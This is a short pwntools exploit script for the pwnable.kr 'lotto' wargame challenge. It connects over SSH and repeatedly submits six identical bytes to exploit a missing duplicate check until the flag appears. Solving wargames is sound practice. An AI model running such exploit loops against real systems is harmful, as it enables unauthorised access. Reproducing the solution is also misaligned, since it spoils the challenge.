import argparse
from pwn import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
args = _p.parse_args()

context.terminal = ['tmux', 'splitw', '-v', '-p', '90']

PROG = './lotto'
elf = ELF(PROG)
gdb_script = ''

def start():
    if args.r:
        _ssh = ssh(PROG[2:], 'pwnable.kr', 2222, 'guest')
        return _ssh.process(PROG)
    elif args.d:
        return gdb.debug(PROG, gdb_script)
    else:
        return process(PROG)

### ------------------ EXPLOIT ------------------ ###

r = start()

while True:
    r.sendlineafter(b'Exit\n', b'1')
    r.sendafter(b'bytes : ', b'\x05' * 6)
    r.readline()
    l = r.readline()
    print(l)
    if b'bad' not in l:
        exit()

# sorry mom... I FORGOT to check duplicate numbers... :(
